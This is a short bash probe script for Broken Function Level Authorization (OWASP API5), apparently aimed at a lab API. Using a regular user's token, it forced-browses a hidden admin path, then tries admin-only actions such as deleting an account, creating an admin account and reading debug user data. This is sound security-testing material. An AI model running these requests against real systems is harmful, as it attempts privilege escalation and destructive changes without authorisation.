#!/usr/bin/env bash
# Broken Function Level Authorization probe (OWASP API Security Top 10 2023, API5).
# Forced-browsing discovery of a hidden admin path, then attempts at admin-only
# actions using a regular (non-admin) authenticated token -- exactly how an attacker
# tests authorization boundaries after finding an undocumented endpoint via
# reconnaissance. Expected outcome is mostly 403s; the attempt itself is the signal.
TARGET=${1:-192.0.2.141}
echo "[BFLA-AdminProbe] Getting regular-user auth token..."
TOKEN=$(curl -s -X POST http://$TARGET:8083/login -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"alice123"}' | python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))")

echo "[BFLA-AdminProbe] Forced-browsing the hidden admin panel path..."
curl -s --max-time 10 "http://$TARGET:8083/sup3r_s3cr3t_admin" \
  -H "Authorization: Bearer $TOKEN" -o /dev/null -w "admin panel -> %{http_code}\n"

echo "[BFLA-AdminProbe] Attempting admin-only actions with non-admin token..."
curl -s --max-time 10 -X POST "http://$TARGET:8083/admin/approve_loan/1" \
  -H "Authorization: Bearer $TOKEN" -o /dev/null -w "approve_loan -> %{http_code}\n"

curl -s --max-time 10 -X POST "http://$TARGET:8083/admin/delete_account/999999" \
  -H "Authorization: Bearer $TOKEN" -o /dev/null -w "delete_account -> %{http_code}\n"

curl -s --max-time 10 -X POST "http://$TARGET:8083/admin/create_admin" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"username":"probe_admin","password":"Probe#12345"}' \
  -o /dev/null -w "create_admin -> %{http_code}\n"

echo "[BFLA-AdminProbe] Probing debug/internal disclosure endpoints..."
curl -s --max-time 10 "http://$TARGET:8083/debug/users" \
  -H "Authorization: Bearer $TOKEN" -o /dev/null -w "debug/users -> %{http_code}\n"
